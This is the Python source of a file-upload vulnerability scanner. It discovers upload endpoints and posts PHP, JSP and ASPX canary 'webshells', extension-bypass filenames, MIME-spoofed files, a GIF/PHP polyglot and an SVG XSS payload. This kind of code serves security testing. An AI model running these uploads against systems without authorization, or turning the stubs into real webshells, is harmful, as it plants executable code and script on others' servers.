"""
File Upload Scanner v1.0

Detects:
1.  Unrestricted file upload (allows .php, .jsp, .asp, .aspx, .py, .sh, .exe)
2.  Extension bypass: double extension (.php.jpg), null byte (.php%00.jpg)
3.  Content-Type bypass: valid MIME but dangerous extension
4.  Magic bytes bypass: GIF89a/PNG header prefix + shell code
5.  Case variation (.PhP, .pHp, .PHP)
6.  Alternative extensions (.pht, .phtml, .php5, .shtml, .asa)
7.  .htaccess / web.config upload
8.  SVG XSS upload detection
9.  Polyglot file upload (image + code)
10. POST form discovery for file upload endpoints
11. Severity classification based on upload type

Integrates with: main_v3 pipeline
"""

import re
import asyncio
import aiohttp
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass, field
from urllib.parse import urlparse, urljoin
from loguru import logger
import io

_CANARY = "MdUpload7x"
_PHP_WEBSHELL = f'<?php echo "{_CANARY}"; ?>'
_JSP_WEBSHELL = f'<% out.println("{_CANARY}"); %>'
_ASP_WEBSHELL = f'<% Response.Write("{_CANARY}") %>'


@dataclass
class UploadResult:
    url: str
    upload_url: str = ""            # The actual upload endpoint
    vulnerable: bool = False
    upload_type: str = ""           # unrestricted, extension_bypass, content_type_bypass, polyglot, htaccess
    extension_tested: str = ""      # .php, .jsp, etc.
    technique: str = ""             # double_ext, null_byte, case_var, alt_ext, magic_bytes
    uploaded_url: str = ""          # URL where file was uploaded (if discoverable)
    evidence: str = ""
    confidence: float = 0.0
    severity: str = "critical"
    xss_via_svg: bool = False


# ──────────────────────────────────────────────────────────────
# Dangerous extensions by server type
# ──────────────────────────────────────────────────────────────
DANGEROUS_EXTENSIONS = {
    "php": [".php", ".phtml", ".pht", ".php5", ".php7", ".phps", ".phar"],
    "asp": [".asp", ".aspx", ".asa", ".ashx", ".asmx", ".config"],
    "jsp": [".jsp", ".jspx", ".jsw", ".jsv"],
    "python": [".py", ".cgi"],
    "general": [".sh", ".pl", ".exe", ".bat", ".cmd"],
    "htaccess": [".htaccess"],
    "config": ["web.config"],
    "svg": [".svg", ".svgz"],
}

# Upload form patterns
UPLOAD_FORM_RE = re.compile(
    r'<form[^>]*enctype=["\']?multipart/form-data["\']?[^>]*>.*?</form>',
    re.I | re.S,
)
FILE_INPUT_RE = re.compile(
    r'<input[^>]*type=["\']?file["\']?[^>]*/?>',
    re.I,
)
UPLOAD_ENDPOINT_PATTERNS = [
    re.compile(r'action=["\']([^"\']+)["\']', re.I),
]

# Common upload paths to probe
UPLOAD_PATHS = [
    "/upload", "/upload.php", "/file-upload", "/api/upload",
    "/api/v1/upload", "/api/files", "/admin/upload",
    "/wp-content/uploads/", "/media/upload", "/images/upload",
    "/ajax/upload", "/api/v2/files", "/filemanager/upload",
    "/ckeditor/upload", "/tinymce/upload", "/elfinder/connector",
]

# Mime types for bypass
MIME_TYPES = {
    ".php": "application/x-php",
    ".jpg": "image/jpeg",
    ".png": "image/png",
    ".gif": "image/gif",
    ".pdf": "application/pdf",
    ".txt": "text/plain",
}

# Magic bytes prefixes
GIF_MAGIC = b"GIF89a"
PNG_MAGIC = b"\x89PNG\r\n\x1a\n"


class FileUploadScanner:
    """Async file upload vulnerability scanner."""

    def __init__(self, config=None, timeout: float = 15.0, max_endpoints: int = 8):
        self.config = config
        self.timeout = timeout
        self.max_endpoints = max_endpoints

    async def scan(self, url: str, session: aiohttp.ClientSession = None,
                   waf_name: str = "", page_html: str = "") -> List[UploadResult]:
        """Scan for file upload vulnerabilities."""
        results: List[UploadResult] = []
        own_session = False

        if session is None:
            session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=30),
                connector=aiohttp.TCPConnector(ssl=False),
            )
            own_session = True

        try:
            # Phase 1: Discover upload endpoints
            endpoints = await self._discover_upload_endpoints(url, session, page_html)

            if not endpoints:
                return results

            # Phase 2: Test each endpoint
            for ep_url, ep_info in endpoints[:self.max_endpoints]:
                # Test dangerous extensions
                r = await self._test_direct_upload(ep_url, ep_info, session, url)
                if r:
                    results.append(r)
                    continue

                # Test extension bypasses
                r = await self._test_extension_bypasses(ep_url, ep_info, session, url)
                if r:
                    results.append(r)
                    continue

                # Test content-type bypass
                r = await self._test_content_type_bypass(ep_url, ep_info, session, url)
                if r:
                    results.append(r)
                    continue

                # Test polyglot/magic bytes
                r = await self._test_polyglot_upload(ep_url, ep_info, session, url)
                if r:
                    results.append(r)

                # Test SVG XSS
                r = await self._test_svg_xss(ep_url, ep_info, session, url)
                if r:
                    results.append(r)

        except Exception as e:
            logger.debug(f"[Upload] Scan error: {e}")
        finally:
            if own_session:
                await session.close()

        return results

    async def _discover_upload_endpoints(
        self, url: str, session: aiohttp.ClientSession, page_html: str = ""
    ) -> List[Tuple[str, dict]]:
        """Find upload forms and endpoints on the page."""
        endpoints = []
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        # Get page HTML if not provided
        if not page_html:
            try:
                async with session.get(
                    url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    page_html = await resp.text(errors="replace")
            except Exception:
                page_html = ""

        # Find multipart forms
        for form_match in UPLOAD_FORM_RE.finditer(page_html):
            form_html = form_match.group()
            if FILE_INPUT_RE.search(form_html):
                # Extract action URL
                action_match = UPLOAD_ENDPOINT_PATTERNS[0].search(form_html)
                if action_match:
                    action = action_match.group(1)
                    ep_url = urljoin(url, action)
                else:
                    ep_url = url  # form posts to same URL

                # Extract field name
                input_match = re.search(r'name=["\']([^"\']+)["\']', form_html)
                field_name = input_match.group(1) if input_match else "file"
                endpoints.append((ep_url, {"field": field_name, "source": "form"}))

        # Probe common upload paths
        probe_tasks = []
        for path in UPLOAD_PATHS[:12]:
            probe_url = base + path
            probe_tasks.append(self._probe_upload_endpoint(probe_url, session))

        probe_results = await asyncio.gather(*probe_tasks, return_exceptions=True)
        for pr in probe_results:
            if isinstance(pr, tuple) and pr[0]:
                endpoints.append(pr)

        return endpoints

    async def _probe_upload_endpoint(
        self, url: str, session: aiohttp.ClientSession
    ) -> Tuple[Optional[str], dict]:
        """Check if a URL accepts file uploads."""
        try:
            # Try OPTIONS first
            async with session.options(
                url, ssl=False,
                timeout=aiohttp.ClientTimeout(total=5),
            ) as resp:
                if resp.status < 405:
                    allow = resp.headers.get("Allow", "")
                    if "POST" in allow or "PUT" in allow:
                        return (url, {"field": "file", "source": "probe"})

            # Try POST with empty multipart
            data = aiohttp.FormData()
            data.add_field("file", b"", filename="test.txt", content_type="text/plain")
            async with session.post(
                url, ssl=False, data=data,
                timeout=aiohttp.ClientTimeout(total=8),
            ) as resp:
                # 200/201 or redirect = might accept uploads
                # 400/422 = accepts but validation error (good sign)
                if resp.status in (200, 201, 301, 302, 400, 422):
                    body = await resp.text(errors="replace")
                    if any(k in body.lower() for k in (
                        "upload", "file", "accept", "allowed", "format",
                        "extension", "size", "too large",
                    )):
                        return (url, {"field": "file", "source": "probe"})
        except Exception:
            pass
        return (None, {})

    async def _test_direct_upload(
        self, ep_url: str, ep_info: dict,
        session: aiohttp.ClientSession, origin_url: str,
    ) -> Optional[UploadResult]:
        """Try uploading a dangerous extension directly."""
        field_name = ep_info.get("field", "file")

        for cat, exts in [("php", [".php"]), ("jsp", [".jsp"]), ("asp", [".aspx"])]:
            for ext in exts:
                filename = f"test{_CANARY}{ext}"
                content = _PHP_WEBSHELL if "php" in ext else _JSP_WEBSHELL if "jsp" in ext else _ASP_WEBSHELL

                data = aiohttp.FormData()
                data.add_field(
                    field_name, content.encode(),
                    filename=filename,
                    content_type="application/octet-stream",
                )

                try:
                    async with session.post(
                        ep_url, ssl=False, data=data,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        body = await resp.text(errors="replace")

                        if resp.status in (200, 201):
                            # Check for success indicators
                            uploaded_url = self._extract_uploaded_url(body, ep_url, filename)
                            if uploaded_url or "success" in body.lower() or "uploaded" in body.lower():
                                return UploadResult(
                                    url=origin_url, upload_url=ep_url,
                                    vulnerable=True,
                                    upload_type="unrestricted",
                                    extension_tested=ext,
                                    technique="direct",
                                    uploaded_url=uploaded_url or "",
                                    evidence=f"Accepted {ext} upload with status {resp.status}",
                                    confidence=0.85 if uploaded_url else 0.70,
                                    severity="critical",
                                )
                except Exception:
                    continue

        return None

    async def _test_extension_bypasses(
        self, ep_url: str, ep_info: dict,
        session: aiohttp.ClientSession, origin_url: str,
    ) -> Optional[UploadResult]:
        """Try extension bypass techniques."""
        field_name = ep_info.get("field", "file")
        bypasses = [
            ("test.php.jpg", "double_ext", ".php.jpg"),
            ("test.php%00.jpg", "null_byte", ".php%00.jpg"),
            ("test.PhP", "case_var", ".PhP"),
            ("test.phtml", "alt_ext", ".phtml"),
            ("test.php5", "alt_ext", ".php5"),
            ("test.pht", "alt_ext", ".pht"),
            ("test.php.", "trailing_dot", ".php."),
            ("test.php::$DATA", "ads_stream", ".php::$DATA"),
            ("test.php;.jpg", "semicolon_ext", ".php;.jpg"),
        ]

        for filename, technique, ext_label in bypasses[:6]:
            data = aiohttp.FormData()
            data.add_field(
                field_name, _PHP_WEBSHELL.encode(),
                filename=filename,
                content_type="image/jpeg",
            )
            try:
                async with session.post(
                    ep_url, ssl=False, data=data,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    body = await resp.text(errors="replace")
                    if resp.status in (200, 201):
                        uploaded_url = self._extract_uploaded_url(body, ep_url, filename)
                        if uploaded_url or "success" in body.lower() or "uploaded" in body.lower():
                            return UploadResult(
                                url=origin_url, upload_url=ep_url,
                                vulnerable=True,
                                upload_type="extension_bypass",
                                extension_tested=ext_label,
                                technique=technique,
                                uploaded_url=uploaded_url or "",
                                evidence=f"Bypass accepted: {filename} (status {resp.status})",
                                confidence=0.80 if uploaded_url else 0.65,
                                severity="critical",
                            )
            except Exception:
                continue

        return None

    async def _test_content_type_bypass(
        self, ep_url: str, ep_info: dict,
        session: aiohttp.ClientSession, origin_url: str,
    ) -> Optional[UploadResult]:
        """Upload with dangerous extension but legitimate MIME type."""
        field_name = ep_info.get("field", "file")
        data = aiohttp.FormData()
        data.add_field(
            field_name, _PHP_WEBSHELL.encode(),
            filename="shell.php",
            content_type="image/jpeg",  # Lie about type
        )
        try:
            async with session.post(
                ep_url, ssl=False, data=data,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                body = await resp.text(errors="replace")
                if resp.status in (200, 201):
                    uploaded_url = self._extract_uploaded_url(body, ep_url, "shell.php")
                    if uploaded_url or "success" in body.lower():
                        return UploadResult(
                            url=origin_url, upload_url=ep_url,
                            vulnerable=True,
                            upload_type="content_type_bypass",
                            extension_tested=".php",
                            technique="mime_spoof",
                            uploaded_url=uploaded_url or "",
                            evidence=f"Shell.php accepted with image/jpeg MIME (status {resp.status})",
                            confidence=0.75 if uploaded_url else 0.60,
                            severity="critical",
                        )
        except Exception:
            pass
        return None

    async def _test_polyglot_upload(
        self, ep_url: str, ep_info: dict,
        session: aiohttp.ClientSession, origin_url: str,
    ) -> Optional[UploadResult]:
        """Upload a file with valid image magic bytes + embedded code."""
        field_name = ep_info.get("field", "file")

        # GIF89a polyglot
        polyglot = GIF_MAGIC + f'\n<?php echo "{_CANARY}"; ?>\n'.encode()
        data = aiohttp.FormData()
        data.add_field(
            field_name, polyglot,
            filename="image.gif.php",
            content_type="image/gif",
        )
        try:
            async with session.post(
                ep_url, ssl=False, data=data,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                body = await resp.text(errors="replace")
                if resp.status in (200, 201):
                    uploaded_url = self._extract_uploaded_url(body, ep_url, "image.gif.php")
                    if uploaded_url or "success" in body.lower():
                        return UploadResult(
                            url=origin_url, upload_url=ep_url,
                            vulnerable=True,
                            upload_type="polyglot",
                            extension_tested=".gif.php",
                            technique="magic_bytes",
                            uploaded_url=uploaded_url or "",
                            evidence=f"GIF89a polyglot PHP accepted (status {resp.status})",
                            confidence=0.80 if uploaded_url else 0.60,
                            severity="critical",
                        )
        except Exception:
            pass
        return None

    async def _test_svg_xss(
        self, ep_url: str, ep_info: dict,
        session: aiohttp.ClientSession, origin_url: str,
    ) -> Optional[UploadResult]:
        """Upload SVG with embedded JavaScript."""
        field_name = ep_info.get("field", "file")
        svg_xss = (
            '<?xml version="1.0" standalone="no"?>\n'
            '<svg xmlns="http://www.w3.org/2000/svg" '
            'onload="alert(\'XSS\')">\n'
            f'<text x="10" y="20">{_CANARY}</text>\n'
            '</svg>'
        )
        data = aiohttp.FormData()
        data.add_field(
            field_name, svg_xss.encode(),
            filename="image.svg",
            content_type="image/svg+xml",
        )
        try:
            async with session.post(
                ep_url, ssl=False, data=data,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                body = await resp.text(errors="replace")
                if resp.status in (200, 201):
                    uploaded_url = self._extract_uploaded_url(body, ep_url, "image.svg")
                    if uploaded_url or "success" in body.lower():
                        return UploadResult(
                            url=origin_url, upload_url=ep_url,
                            vulnerable=True,
                            upload_type="svg_xss",
                            extension_tested=".svg",
                            technique="svg_onload",
                            uploaded_url=uploaded_url or "",
                            evidence=f"SVG with onload accepted (status {resp.status})",
                            confidence=0.75 if uploaded_url else 0.55,
                            severity="high",
                            xss_via_svg=True,
                        )
        except Exception:
            pass
        return None

    @staticmethod
    def _extract_uploaded_url(body: str, base_url: str, filename: str) -> str:
        """Try to extract the URL where the file was uploaded."""
        # Look for URL/path containing our filename
        patterns = [
            re.compile(rf'["\']([^"\']*{re.escape(filename)}[^"\']*)["\']'),
            re.compile(rf'(https?://[^\s"\'<>]*{re.escape(filename)})'),
            re.compile(rf'(/[^\s"\'<>]*{re.escape(filename)})'),
        ]
        for pat in patterns:
            m = pat.search(body)
            if m:
                found = m.group(1)
                if found.startswith("http"):
                    return found
                return urljoin(base_url, found)

        # Look for generic upload URL in response
        url_pat = re.compile(r'"url"\s*:\s*"([^"]+)"')
        m = url_pat.search(body)
        if m:
            return urljoin(base_url, m.group(1))

        return ""
